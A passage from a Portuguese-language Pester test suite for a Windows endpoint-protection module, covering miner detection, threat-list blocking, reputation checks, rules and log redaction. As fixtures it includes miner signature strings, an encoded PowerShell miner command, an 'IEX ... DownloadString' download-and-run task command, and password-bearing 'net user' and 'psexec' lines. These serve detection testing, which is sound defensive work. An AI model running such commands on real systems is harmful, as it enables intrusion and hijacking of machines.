                $h = $ps.BeginInvoke()
                Get-MDPanelState $s.LocalEndpoint.Port 4000 | Should -Be $c[2]
                [void]$ps.EndInvoke($h); $s.Stop()
            }
        }
    }
    It 'religa na hora quando o processo sumiu' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDPanelState { 'Parado' }
            Invoke-MDPanelWatchdog | Should -Be 'tinha sido encerrado'
            Invoke-MDPanelWatchdog | Should -BeNullOrEmpty
            Should -Invoke Restart-MDPanel -Times 1 -Exactly
        }
    }
    It 'travado só é encerrado na terceira vez seguida' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDPanelState { 'Travado' }
            Mock Get-MDPanelProcess { [pscustomobject]@{ ProcessId = 9; CreationDate = (Get-Date).AddHours(-2) } }
            Invoke-MDPanelWatchdog | Should -BeNullOrEmpty
            Invoke-MDPanelWatchdog | Should -BeNullOrEmpty
            Invoke-MDPanelWatchdog | Should -Be 'estava travado, sem responder'
            $script:MDPainelReligado = @()
            Invoke-MDPanelWatchdog -Insistir | Should -Be 'estava travado, sem responder'
        }
    }
    It 'não mexe em quem está partindo, na instalação, na desinstalação nem na porta de outro programa' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDPanelState { 'Parado' }
            Mock Get-MDPanelProcess { [pscustomobject]@{ ProcessId = 9; CreationDate = (Get-Date).AddSeconds(-40) } }
            foreach ($i in 1..4) { Invoke-MDPanelWatchdog | Should -BeNullOrEmpty }
            # Já tinha atendido depois de abrir: não está partindo, travou
            $script:MDPainelVivoEm = (Get-Date).AddSeconds(-10)
            Invoke-MDPanelWatchdog | Should -Be 'estava travado, sem responder'
            $script:MDPainelReligado = @()
            Mock Get-MDPanelProcess { }
            Set-MDPanelPause
            Invoke-MDPanelWatchdog | Should -BeNullOrEmpty
            Set-MDPanelPause -Fim
            Mock Read-MDGuardState { @{ Ativa = $false; Tarefas = @(); Arquivos = @() } }
            Invoke-MDPanelWatchdog | Should -BeNullOrEmpty
            Mock Read-MDGuardState { @{ Ativa = $true; Tarefas = @([pscustomobject]@{ Nome = 'Mais Detect' }); Arquivos = @() } }
            Mock Get-MDPanelState { 'Outro' }
            Invoke-MDPanelWatchdog; Invoke-MDPanelWatchdog
            Should -Invoke Restart-MDPanel -Times 1 -Exactly
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Mensagem -like 'Outro programa*' }
        }
    }
    It 'derrubado várias vezes vira alerta crítico e depois espaça' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDPanelState { 'Parado' }
            $a = Get-Date
            $script:MDPainelReligado = @($a.AddMinutes(-20), $a.AddMinutes(-10))
            Invoke-MDPanelWatchdog | Should -Not -BeNullOrEmpty
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Gravidade -eq 'Critico' }
            $script:MDPainelReligado = @(30, 20, 10, 5, 2 | ForEach-Object { $a.AddMinutes(-$_) })
            Invoke-MDPanelWatchdog | Should -BeNullOrEmpty
        }
    }
}

Describe 'Vigia de mineração inteligente' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        $script:d = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($script:d)
        $script:falso = Join-Path $script:d 'atualizador.exe'
        [IO.File]::WriteAllBytes($script:falso, ([byte[]](77, 90) + (New-Object byte[] 4000) + [Text.Encoding]::ASCII.GetBytes(' stratum+tcp:// donate-level xmrig randomx cryptonight ')))
        $script:bom = Join-Path $script:d 'erp.exe'; [IO.File]::WriteAllBytes($script:bom, (New-Object byte[] 4000))
        Mock -ModuleName MaisDetect.Protect Get-MDFileSignature { 'Invalida' }
        Mock -ModuleName MaisDetect.Protect Get-MDPersistItem { }
        Mock -ModuleName MaisDetect.Protect Get-MDOutboundConnection { }
        Mock -ModuleName MaisDetect.Protect Get-MDPoolAddress { @{} }
        $global:MDProcs = @()
        Mock -ModuleName MaisDetect.Protect Get-MDProcessTable { $global:MDProcs }
        function global:MDP($id, $nome, $cam, $linha = '', $cpu = 0) { [pscustomobject]@{ ProcessId = $id; Name = $nome; ExecutablePath = $cam; CommandLine = $linha; KernelModeTime = [long]$cpu; UserModeTime = 0 } }
        function global:MDScan([int]$Rodadas = 1, [double]$Pct = 0, [scriptblock]$Antes) {
            InModuleScope MaisDetect.Protect -Parameters @{ r = $Rodadas; p = $Pct } {
                param($r, $p)
                $pol = Get-MDDefaultPolicy; $st = New-MDMiningState; $x = @()
                for ($k = 0; $k -lt $r; $k++) {
                    $x = @(Get-MDMiningScan -Estado $st -Policy $pol)
                    foreach ($c in @($st.Cpu.Keys)) { $st.Cpu[$c].Quando = $st.Cpu[$c].Quando.AddSeconds(-60) }
                    $st.Ultima = $st.Ultima.AddSeconds(-60)
                    foreach ($q in $global:MDProcs) { if ($q.ProcessId -gt 100) { $q.KernelModeTime += [long]($p / 100 * 600000000 * [Environment]::ProcessorCount) } elseif ($q.ProcessId -eq 0) { $q.KernelModeTime += [long]($global:MDOcioso / 100 * 600000000 * [Environment]::ProcessorCount) } }
                }
                $x
            }
        }
        $global:MDOcioso = 100
    }
    It 'minerador com nome trocado é pego sem usar CPU; programa comum não' {
        $global:MDProcs = @((MDP 200 'atualizador.exe' $script:falso), (MDP 201 'erp.exe' $script:bom))
        $r = @(MDScan)
        $r.Count | Should -Be 1
        $r[0].Pid | Should -Be 200; $r[0].Forte | Should -BeTrue; $r[0].Prova | Should -Be 'Conteudo'
        $j = Get-Content (Join-Path $env:MAISDETECT_HOME 'mineracao.json') -Raw | ConvertFrom-Json
        $j.Processos | Should -Be 2; $j.Examinados | Should -Be 2; @($j.Suspeitos).Count | Should -Be 1
    }
    It 'assinado que cita mineração (antivírus) não é tocado; assinatura duvidosa só alerta' {
        $global:MDProcs = @(MDP 200 'atualizador.exe' $script:falso)
        Mock -ModuleName MaisDetect.Protect Get-MDFileSignature { 'Valida' }
        @(MDScan).Count | Should -Be 0
        Mock -ModuleName MaisDetect.Protect Get-MDFileSignature { 'Duvidosa' }
        $r = @(MDScan); $r.Count | Should -Be 1; $r[0].Forte | Should -BeFalse
    }
    It 'processo do Windows usado como esconderijo' {
        $global:MDProcs = @((MDP 300 'svchost.exe' 'C:\Windows\System32\svchost.exe' 'C:\Windows\system32\svchost.exe -k netsvcs'), (MDP 301 'svchost.exe' 'C:\Windows\System32\svchost.exe' 'svchost.exe -o stratum+tcp://x:3333'), (MDP 302 'svchost.exe' 'C:\Windows\System32\svchost.exe' 'C:\Windows\System32\svchost.exe'))
        $r = @(MDScan)
        $r.Count | Should -Be 2
        ($r | Where-Object Pid -eq 301).Prova | Should -Be 'Injetado'
        ($r | Where-Object Pid -eq 302).Forte | Should -BeFalse
    }
    It 'fecha só o processo do esconderijo, sem mexer no arquivo do Windows' {
        InModuleScope MaisDetect.Protect {
            Mock Stop-Process { }; Mock Write-MDAlert { }; Mock Invoke-MDThreatRemoval { }; Mock New-NetFirewallRule { }
            $d = [pscustomobject]@{ Pid = 999999; Nome = 'svchost.exe'; Caminho = 'C:\Windows\System32\svchost.exe'; Motivo = 'x'; Forte = $true; Ips = @(); Cpu = 1; Prova = 'Injetado' }
            Invoke-MDMiningResponse -Deteccao $d -Policy (Get-MDDefaultPolicy) -Estado (New-MDMiningState) -Confirm:$false | Should -BeTrue
            Should -Invoke Stop-Process -Times 1 -Exactly
            Should -Invoke Invoke-MDThreatRemoval -Times 0 -Exactly
            Should -Invoke New-NetFirewallRule -Times 0 -Exactly
        }
    }
    It 'pool conhecido na porta 443 com CPU de 35%, e pool em porta comum sem CPU' {
        Mock -ModuleName MaisDetect.Protect Get-MDPoolAddress { @{ '203.0.113.9' = 'xmr.nanopool.org' } }
        Mock -ModuleName MaisDetect.Protect Get-MDOutboundConnection { [pscustomobject]@{ Pid = 201; Ip = '203.0.113.9'; Porta = 443 } }
        $global:MDProcs = @((MDP 0 'System Idle Process' ''), (MDP 201 'erp.exe' $script:bom))
        $r = @(MDScan 4 35); $r.Count | Should -Be 1; $r[0].Prova | Should -Be 'Rede'; $r[0].Forte | Should -BeTrue
        $r = @(MDScan 1 0); $r[0].Forte | Should -BeFalse
        Mock -ModuleName MaisDetect.Protect Get-MDOutboundConnection { [pscustomobject]@{ Pid = 201; Ip = '203.0.113.9'; Porta = 9000 } }
        $r = @(MDScan 1 0); $r[0].Forte | Should -BeTrue
    }
    It 'CPU que nenhum processo explica vira alerta após 10 min; normal não' {
        $global:MDProcs = @((MDP 0 'System Idle Process' ''), (MDP 201 'erp.exe' $script:bom))
        $global:MDOcioso = 40
        $r = @(MDScan 13 5); $r.Count | Should -Be 1; $r[0].Motivo | Should -BeLike '*escondido*'; $r[0].Forte | Should -BeFalse
        $global:MDOcioso = 95; @(MDScan 13 5).Count | Should -Be 0
    }
    It 'comando codificado, config.json de minerador e serviço com nome trocado' {
        $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('x.exe -o stratum+tcp://a:3333'))
        Test-MDMinerCommand -Nome 'powershell.exe' -Linha "powershell -nop -enc $enc" | Should -Not -BeNullOrEmpty
        Set-Content (Join-Path $script:d 'config.json') '{"donate-level":1,"pools":[{"url":"a"}]}'
        $global:MDProcs = @((MDP 0 'System Idle Process' ''), (MDP 201 'erp.exe' $script:bom))
        (@(MDScan 1 0))[0].Forte | Should -BeFalse
        (@(MDScan 4 40))[0].Forte | Should -BeTrue
        InModuleScope MaisDetect.Protect -Parameters @{ f = $script:falso } { param($f)
            Mock Get-MDPersistItem { New-MDPersistItem -Tipo 'Servico' -Nome 'bom' -Comando 'C:\Windows\System32\svchost.exe -k x'; New-MDPersistItem -Tipo 'Tarefa' -Nome 'baixa' -Comando 'powershell -c "IEX (New-Object Net.WebClient).DownloadString(1)"'; New-MDPersistItem -Tipo 'Servico' -Nome 'ruim' -Comando "`"$f`"" }
            $r = @(Get-MDMinerPersistence -Policy (Get-MDDefaultPolicy)); $r.Count | Should -Be 2
            ($r | Where-Object Motivo -like '*ruim*').Forte | Should -BeTrue
            ($r | Where-Object Motivo -like '*baixa*').Forte | Should -BeFalse
        }
    }
    It 'política antiga com 70% passa para 30%' {
        $a = Join-Path $script:d 'p.json'; Set-Content $a '{"ClientId":"t","Mineracao":{"Ativo":true,"CpuLimite":70}}'
        (Import-MDPolicy -Path $a).Mineracao.CpuLimite | Should -Be 30
    }
}

Describe 'Listas prontas e reputação' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        Mock -ModuleName MaisDetect.Protect New-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Set-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Get-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Remove-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Write-EventLog { }
        Mock -ModuleName MaisDetect.Protect New-EventLog { }
        Mock -ModuleName MaisDetect.Protect Start-ScheduledTask { }
        Mock -ModuleName MaisDetect.Protect Get-ScheduledTask { }
        Mock -ModuleName MaisDetect.Protect Invoke-WebRequest { [pscustomobject]@{ Content = "# minha`r`n45.198.224.9/24 # x`n8.8.4.4;`n10.0.0.0/8`nlixo`n999.1.1.1`n2a00:1::5/32`n" } }
        $script:pol = InModuleScope MaisDetect.Protect { Get-MDDefaultPolicy }
        $pol.ListasAmeacas.Fontes = @('atacantes-mais-dados')
    }
    It 'política antiga ganha as listas novas e mantém desligada a que o usuário desligou' {
        $a = Join-Path $TestDrive 'antiga.json'
        '{"ClientId":"c1","ListasAmeacas":{"Ativo":true,"Fontes":[],"FontesPersonalizadas":[]}}' | Set-Content $a
        (Import-MDPolicy -Path $a).ListasAmeacas.Fontes | Should -Be @('atacantes-mais-dados', 'abuseipdb', 'ipsum')
        '{"ClientId":"c1","ListasAmeacas":{"Ativo":true,"CatalogoVersao":2,"Fontes":["ipsum"],"FontesPersonalizadas":[]}}' | Set-Content $a
        (Import-MDPolicy -Path $a).ListasAmeacas.Fontes | Should -Be @('ipsum')
    }
    It 'lista pequena vira regra só de entrada, com redes corrigidas e sem rede local' {
        $st = Update-MDThreatList -Policy $pol -Confirm:$false
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -Exactly -ParameterFilter { $Direction -eq 'Inbound' -and (@($RemoteAddress) -join ' ') -eq '45.198.224.0/24 8.8.4.4 2a00:1::/32' }
        $st.Fontes[0].Modo | Should -Be 'Firewall'
        $st.Fontes[0].Ignoradas | Should -Be 3
    }
    It 'lista grande não vai para o firewall e bloqueia na primeira tentativa' {
        InModuleScope MaisDetect.Protect -Parameters @{ pol = $pol } {
            param($pol)
            $antes = $script:MDThreatFirewallMax
            $script:MDThreatFirewallMax = 2
            try { $st = Update-MDThreatList -Policy $pol -Confirm:$false } finally { $script:MDThreatFirewallMax = $antes }
            $st.Fontes[0].Modo | Should -Be 'Tentativa'
            Should -Invoke New-NetFirewallRule -Times 0
            $ix = Import-MDThreatIndex -Policy $pol
            Find-MDThreatList -Indice $ix -Ip '45.198.224.200' | Should -BeLike '*Mais Dados'
            Find-MDThreatList -Indice $ix -Ip '2a00:1::99' | Should -BeLike '*Mais Dados'
            Find-MDThreatList -Indice $ix -Ip '45.198.225.1' | Should -BeNullOrEmpty
            Find-MDThreatList -Indice $ix -Ip '10.1.1.1' | Should -BeNullOrEmpty
            $est = @{ Bloqueados = @{}; Avisados = @{} }
            $f = [pscustomobject]@{ Ip = '45.198.224.200'; Fonte = 'RDP conexão (131)' }
            (Test-MDThreatAttempt -Falha $f -Indice $ix -Estado $est).DeLista | Should -BeTrue
        }
    }
    It 'IP liberado depois sai da regra sem baixar a lista de novo' {
        Update-MDThreatList -Policy $pol -Confirm:$false | Out-Null
        $pol.Allowlist = @($pol.Allowlist) + '45.198.224.7'
        Update-MDThreatList -Policy $pol -Confirm:$false | Out-Null
        Should -Invoke -ModuleName MaisDetect.Protect Invoke-WebRequest -Times 1 -Exactly
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -Exactly -ParameterFilter { @($RemoteAddress) -notcontains '45.198.224.0/24' }
    }
    It 'painel escolhe as listas prontas, troca endereço do GitHub e nunca mostra a chave' {
        $st = Set-MDBlockingConfig -ListasProntas 'ipsum', 'redes-sequestradas' -AbuseIPDBChave ('a' * 76 + 'wxyz') -VirusTotalAtivo $false -FontesPersonalizadas @(@{ Nome = 'n'; Url = 'https://github.com/a/b/blob/main/x.txt' }) -Confirm:$false
        (Import-MDPolicy).ListasAmeacas.Fontes | Should -Be @('ipsum', 'spamhaus-drop-v4', 'spamhaus-drop-v6')
        $st.ListasAmeacas.FontesPersonalizadas[0].Url | Should -Be 'https://raw.githubusercontent.com/a/b/main/x.txt'
        $r = $st.ListasAmeacas.Reputacao
        $r[0].ChaveFinal | Should -Be 'wxyz'
        $r[1].Ativo | Should -BeFalse
        ($st | ConvertTo-Json -Depth 8) | Should -Not -BeLike '*aaaaaaaa*'
        { Set-MDBlockingConfig -FontesPersonalizadas @(@{ Nome = 'ipsum'; Url = 'https://x.com/1' }) -Confirm:$false } | Should -Throw '*reservado*'
        { Set-MDBlockingConfig -VirusTotalChave 'curta' -Confirm:$false } | Should -Throw '*inválida*'
        (Set-MDBlockingConfig -ListasProntas @() -Confirm:$false).ListasAmeacas.Catalogo.Ativa | Should -Not -Contain $true
    }
    It 'reputação: nota ruim bloqueia, guarda a resposta e não consulta rede local' {
        InModuleScope MaisDetect.Protect -Parameters @{ pol = $pol } {
            param($pol)
            $pol.Reputacao.AbuseIPDBChave = 'x' * 80; $pol.Reputacao.VirusTotalChave = 'y' * 64
            $global:MDPedidos = 0; $global:MDCodigo = 200
            Mock Start-MDReputationRequest {
                $global:MDPedidos++
                $r = New-Object System.Net.Http.HttpResponseMessage([System.Net.HttpStatusCode]$global:MDCodigo)
                $txt = '{"data":{"abuseConfidenceScore":10,"totalReports":1,"isWhitelisted":false}}'
                if ($Servico -eq 'VirusTotal') { $txt = '{"data":{"attributes":{"last_analysis_stats":{"malicious":9}}}}' }
                $r.Content = New-Object System.Net.Http.StringContent($txt)
                [System.Threading.Tasks.Task]::FromResult($r)
            }
            $e = New-MDReputationState
            Add-MDReputationQuery -Estado $e -Ip '192.168.1.5' -Policy $pol | Out-Null
            Step-MDReputation -Estado $e -Policy $pol | Out-Null
            $global:MDPedidos | Should -Be 0
            Add-MDReputationQuery -Estado $e -Ip '45.1.1.1' -Policy $pol | Should -BeNullOrEmpty
            $ruins = @(1..4 | ForEach-Object { Step-MDReputation -Estado $e -Policy $pol })
            $ruins.Count | Should -Be 1
            $ruins[0].Motivo | Should -BeLike 'VirusTotal: 9*'
            Save-MDReputationState $e
            Add-MDReputationQuery -Estado (New-MDReputationState) -Ip '45.1.1.1' -Policy $pol | Should -BeLike 'VirusTotal*'
            $global:MDCodigo = 429
            $e.Canais.AbuseIPDB.ProximaEm = [datetime]::MinValue
            Add-MDReputationQuery -Estado $e -Ip '45.1.1.2' -Policy $pol | Out-Null
            1..3 | ForEach-Object { Step-MDReputation -Estado $e -Policy $pol } | Out-Null
            $e.Canais.AbuseIPDB.Erro | Should -BeLike 'Limite*'
            $e.Canais.AbuseIPDB.PausaAte | Should -BeGreaterThan (Get-Date)
        }
    }
}

Describe 'Regras: estágios' {
    BeforeEach { $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $env:MAISDETECT_HOME | Out-Null }

    It 'as regras vêm em ordem de número e só as combinadas com o Ricardo vêm em Observar' {
        $r = @(Get-MDRule)
        ($r.Id -join ',') | Should -Be (@(1..117) -join ',')
        (@($r | Where-Object Estagio -eq 'Observar').Id -join ',') | Should -Be '9,10,12,17,18,19,33,34,35,39,40,42,43,44,47,49,52,53,54,56,57,58,59,61,62,63,64,67,68,69,83,84,85,86,88,89,92,93,94,99,101,102,103,104,105,106,107'
        @($r | Where-Object Estagio -eq 'Desligado').Count | Should -Be 0
    }
    It 'política antiga, sem Regras, usa o padrão' {
        Get-MDRuleStage -Id 1 -Policy ([pscustomobject]@{ ClientId = 'x' }) | Should -Be 'Ativado'
        Get-MDRuleStage -Id 12 -Policy ([pscustomobject]@{ ClientId = 'x' }) | Should -Be 'Observar'
    }
    It 'muda, grava na política e registra nos Logs' {
        '{ "ClientId": "x" }' | Set-Content (Join-Path $env:MAISDETECT_HOME 'policy.json')
        $m = @(Set-MDRule -Estagios @{ 12 = 'Ativado'; 7 = 'Desligado' } -Usuario 'painel' -Confirm:$false)
        $m.Count | Should -Be 2
        Get-MDRuleStage -Id 12 -Policy (Import-MDPolicy) | Should -Be 'Ativado'
        Get-MDRuleStage -Id 7 -Policy (Import-MDPolicy) | Should -Be 'Desligado'
        $l = Get-MDRegistro -Tipo 'Configuração'
        $l.Total | Should -Be 2
        ($l.Itens.Mensagem -join '|') | Should -Match 'Regra 7 \(WMI\) mudou de Ativado para Desligado'
        @(Get-MDRule | Where-Object Id -eq 7)[0].Em30Dias | Should -Be 0
    }
    It 'recusa regra, estágio e máquina essencial inválidos' {
        { Set-MDRule -Estagios @{ 999 = 'Ativado' } -Confirm:$false } | Should -Throw
        { Set-MDRule -Estagios @{ 1 = 'Talvez' } -Confirm:$false } | Should -Throw
        { Set-MDRule -Essenciais 'abc' -Confirm:$false } | Should -Throw
        { Set-MDRule -Essenciais '10.0.0.0/8' -Confirm:$false } | Should -Throw
    }
    It 'só pede senha para baixar a proteção' {
        Test-MDRuleLowering -Estagios @{ 12 = 'Ativado' } | Should -BeFalse
        Test-MDRuleLowering -Estagios @{ 1 = 'Observar' } | Should -BeTrue
        Test-MDRuleLowering -Essenciais '192.168.0.5' | Should -BeTrue
        Test-MDRuleLowering -Essenciais @() | Should -BeFalse
    }
}

Describe 'Logs' {
    BeforeEach { $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $env:MAISDETECT_HOME | Out-Null }

    It 'grava, filtra e conta por regra' {
        Write-MDRegistro -Tipo 'Regra' -Regra 6 -Gravidade 'Alerta' -Mensagem 'PsExec em C:\Temp "x"' -Origem '192.168.0.9'
        Write-MDRegistro -Tipo 'Regra' -Regra 16 -Gravidade 'Critico' -Mensagem 'Ação com acento'
        Write-MDRegistro -Tipo 'Teste' -Regra 16 -Mensagem 'teste'
        (Get-MDRegistro).Total | Should -Be 3
        (Get-MDRegistro -Regra 6).Itens[0].Mensagem | Should -Be 'PsExec em C:\Temp "x"'
        (Get-MDRegistro -Gravidade 'Critico').Itens[0].Mensagem | Should -Be 'Ação com acento'
        (Get-MDRegistro -Texto 'c:\temp').Total | Should -Be 1
        (Get-MDRegistro -Texto '192.168.0.9').Total | Should -Be 1
        (Get-MDRegistro -Pular 1 -Quantos 1).Itens.Count | Should -Be 1
        @(Get-MDRule | Where-Object Id -eq 16)[0].Em30Dias | Should -Be 1
    }
    It 'apaga só o que passou de 90 dias' {
        Write-MDRegistro -Tipo 'Regra' -Mensagem 'hoje'
        $p = Join-Path $env:MAISDETECT_HOME 'registros'
        foreach ($d in 95, 80) { '{}' | Set-Content (Join-Path $p ((Get-Date).AddDays(-$d).ToString('yyyy-MM-dd') + '.jsonl')) }
        InModuleScope MaisDetect.Protect { Clear-MDRegistro }
        @(Get-ChildItem $p -Filter *.jsonl).Count | Should -Be 2
    }
    It 'esconde a senha: <L>' -ForEach @(
        @{ L = 'net user joao Segredo99 /add' }, @{ L = 'net use Z: \\srv\c$ Segredo99 /user:adm' }, @{ L = 'psexec \\srv -u adm -p Segredo99 cmd' }
        @{ L = 'app.exe --password=Segredo99' }, @{ L = 'app.exe /senha:Segredo99' }, @{ L = 'curl ftp://adm:Segredo99@host/x' }, @{ L = 'wmic /node:x /user:a /password:"Segredo99 b"' }
    ) { Hide-MDSecret $L | Should -Not -Match 'Segredo99' }
    It 'não estraga texto comum: <L>' -ForEach @(
        @{ L = 'ssh -p 2222 host' }, @{ L = 'errou a senha de 5 contas diferentes' }, @{ L = 'net user joao /delete' }, @{ L = "errou a senha 12 vezes na conta 'joao'" }
    ) { Hide-MDSecret $L | Should -Be $L }
    It 'o alerta também vai para os Logs' {
        InModuleScope MaisDetect.Protect { Write-MDAlert -Tipo 'ForcaBruta' -Regra 21 -Acao 'Bloqueou' -Origem '203.0.113.9' -Mensagem 'IP 203.0.113.9 bloqueado' | Out-Null }
        $i = (Get-MDRegistro -Regra 21).Itens[0]
        $i.Tipo | Should -Be 'Força bruta'; $i.Acao | Should -Be 'Bloqueou'; $i.Origem | Should -Be '203.0.113.9'
    }
}

Describe 'Máquina interna atacando (regras 1 a 5)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $env:MAISDETECT_HOME | Out-Null
        InModuleScope MaisDetect.Protect {
            $script:Pol = Get-MDDefaultPolicy; $script:Pol.Allowlist = @('192.168.0.0/24')
            $script:MDEssCache = @(); $script:MDEssEm = Get-Date
            $script:Est = New-MDRuleState; $script:Est.HistoricoPronto = $true; $script:Est.Locais = @('192.168.0.1')
            function script:Falha([string]$U, [string]$Cod = '0xc000006a', [string]$Ip = '192.168.0.50', [string]$Fonte = 'Logon do Windows (4625)') {
                Test-MDInternalFailure -Estado $script:Est -Policy $script:Pol -Falha ([pscustomobject]@{ Ip = $Ip; Usuario = $U; Quando = (Get-Date); Fonte = $Fonte; Codigo = $Cod })
            }
            function script:Dec([string]$Ip) { [pscustomobject]@{ Ip = $Ip; Regra = 1; Bloquear = $true; Chave = $Ip; Motivo = 'teste' } }
            function script:Bloq([string]$Ip) { Invoke-MDInternalBlock -Decisao (Dec $Ip) -Policy $script:Pol -Estado $script:Est }
            Mock Sync-MDIpBlockRules { }
        }
    }
    It 'regra 1: 5 contas diferentes, não 4' {
        InModuleScope MaisDetect.Protect {
            foreach ($i in 1..4) { Falha "u$i" | Should -BeNullOrEmpty }
            (Falha 'EMP\U4') | Should -BeNullOrEmpty
            $d = Falha 'u5@emp.local'; $d.Regra | Should -Be 1; $d.Bloquear | Should -BeTrue
        }
    }
    It 'regra 1: computador de uso comum, com contas conhecidas, não dispara' {
        InModuleScope MaisDetect.Protect {
            foreach ($i in 1..6) { Add-MDKnownLogon -Estado $script:Est -Ip '192.168.0.50' -Usuario "u$i" }
            foreach ($i in 1..6) { Falha "u$i" | Should -BeNullOrEmpty }
        }
    }
    It 'regra 2: 3 contas que não existem' {
        InModuleScope MaisDetect.Protect {
            Falha 'a' '0xc0000064' | Should -BeNullOrEmpty; Falha 'b' '0xc0000064' | Should -BeNullOrEmpty
            (Falha 'c' '0xc0000064').Regra | Should -Be 2
        }
    }
    It 'regra 3 na conta nunca usada; regra 4 na conhecida, que só bloqueia com 100 erros' {
        InModuleScope MaisDetect.Protect {
            foreach ($i in 1..9) { Falha 'adm' | Should -BeNullOrEmpty }
            (Falha 'adm').Regra | Should -Be 3
            Add-MDKnownLogon -Estado $script:Est -Ip '192.168.0.60' -Usuario 'EMP\maria'
            foreach ($i in 1..9) { Falha 'maria' -Ip '192.168.0.60' | Should -BeNullOrEmpty }
            foreach ($i in 10..99) { $d = Falha 'maria' -Ip '192.168.0.60' }
            $d.Regra | Should -Be 4; $d.Bloquear | Should -BeFalse
            (Falha 'maria' -Ip '192.168.0.60').Bloquear | Should -BeTrue
        }
    }
    It 'sem o histórico pronto, a regra 3 não bloqueia' {
        InModuleScope MaisDetect.Protect { $script:Est.HistoricoPronto = $false; foreach ($i in 1..10) { $d = Falha 'adm' }; $d.Regra | Should -Be 4; $d.Bloquear | Should -BeFalse }
    }
    It 'a mesma tentativa em dois logs conta uma vez; senha vencida e conta de computador não contam' {
        InModuleScope MaisDetect.Protect {
            foreach ($i in 1..9) { Falha 'adm' | Should -BeNullOrEmpty; Falha 'adm' -Fonte 'Kerberos (4771)' -Cod '' | Should -BeNullOrEmpty }
            foreach ($i in 1..30) { Falha "v$i" '0xc0000071' -Ip '192.168.0.70' | Should -BeNullOrEmpty; Falha "PC$i$" -Ip '192.168.0.71' | Should -BeNullOrEmpty }
        }
    }
    It 'bloqueia só a máquina, por 1 hora, mesmo na rede liberada; se insistir, 24 horas' {
        InModuleScope MaisDetect.Protect {
            Bloq '192.168.0.50' | Should -Be 'Bloqueou'
            $a = @(Get-MDAction); $a.Count | Should -Be 1; $a[0].Alvo | Should -Be '192.168.0.50'
            (([datetime]$a[0].ExpiraEm) - (Get-Date)).TotalMinutes | Should -BeLessThan 61
            Set-MDActionStatus -Ids @([string]$a[0].Id) -Status 'Desfeita'
            $script:Est.Avisos.Clear()
            Bloq '192.168.0.50' | Should -Be 'Bloqueou'
            (([datetime]@(Get-MDAction)[0].ExpiraEm) - (Get-Date)).TotalHours | Should -BeGreaterThan 23
            (Get-MDRegistro -Regra 1).Itens[0].Acao | Should -Be 'Bloqueou'
        }
    }
    It 'não bloqueia essencial, em Observar, pausado, nem a 4ª máquina em 1 hora' {
        InModuleScope MaisDetect.Protect {
            $script:Pol.Regras.Essenciais = @('192.168.0.51')
            Bloq '192.168.0.51' | Should -Be 'Aguarda decisão'
            Bloq '192.168.0.1' | Should -Be 'Avisou'
            foreach ($i in 1..10) { Add-MDKnownLogon -Estado $script:Est -Ip '192.168.0.52' -Usuario "w$i" }
            Bloq '192.168.0.52' | Should -Be 'Aguarda decisão'
            $script:Pol.Regras.Estagios = [pscustomobject]@{ '1' = 'Observar' }
            Bloq '192.168.0.53' | Should -Be 'Só observou'
            $script:Pol.Regras.Estagios = [pscustomobject]@{ '1' = 'Desligado' }
            Bloq '192.168.0.54' | Should -Be ''
            $script:Pol.Regras.Estagios = [pscustomobject]@{}; $script:Pol.BloqueioPausado = $true
            Bloq '192.168.0.55' | Should -Be 'Aguarda decisão'
            $script:Pol.BloqueioPausado = $false
            @(Get-MDAction).Count | Should -Be 0
            foreach ($i in 61..63) { Bloq "192.168.0.$i" | Should -Be 'Bloqueou' }
            Bloq '192.168.0.64' | Should -Be 'Aguarda decisão'
            @(Get-MDAction).Count | Should -Be 3
        }
    }
    It 'regra 5: dois tipos diferentes sim; PsExec + WMI não; regra em Observar não conta' {
        InModuleScope MaisDetect.Protect {
            $par = @{ Policy = $script:Pol; Estado = $script:Est; Texto = 'x'; Origem = '192.168.0.80' }
            [void](Invoke-MDRuleHit -Regra 6 @par); [void](Invoke-MDRuleHit -Regra 7 @par)
            @(Get-MDAction).Count | Should -Be 0
            [void](Invoke-MDRuleHit -Regra 12 @par)
            @(Get-MDAction).Count | Should -Be 0
            [void](Invoke-MDRuleHit -Regra 15 @par)
            @(Get-MDAction).Count | Should -Be 1
            (Get-MDRegistro -Regra 5).Itens[0].Acao | Should -Be 'Bloqueou'
        }
    }
    It 'caminho completo: máquina liberada testando contas é bloqueada; IP de fora segue a força bruta' {
        InModuleScope MaisDetect.Protect {
            $cont = @{ FalhasLogin = 0; IpsBloqueados = 0 }
            $script:Pol.Reputacao.AbuseIPDBAtivo = $false; $script:Pol.Reputacao.VirusTotalAtivo = $false
            $par = @{ Policy = $script:Pol; Regras = $script:Est; ForcaBruta = (New-MDBruteForceState); Reputacao = (New-MDReputationState); Contadores = $cont }
            foreach ($i in 1..5) { [void](Invoke-MDLoginRule @par -Falha ([pscustomobject]@{ Ip = '192.168.0.90'; Usuario = "z$i"; Quando = (Get-Date); Fonte = 'Logon do Windows (4625)'; Codigo = ''; Inexistente = $false })) }
            foreach ($i in 1..2) { [void](Invoke-MDLoginRule @par -Falha ([pscustomobject]@{ Ip = '203.0.113.7'; Usuario = 'adm'; Quando = (Get-Date); Fonte = 'FTP (FileZilla)'; Codigo = ''; Inexistente = $false })) }
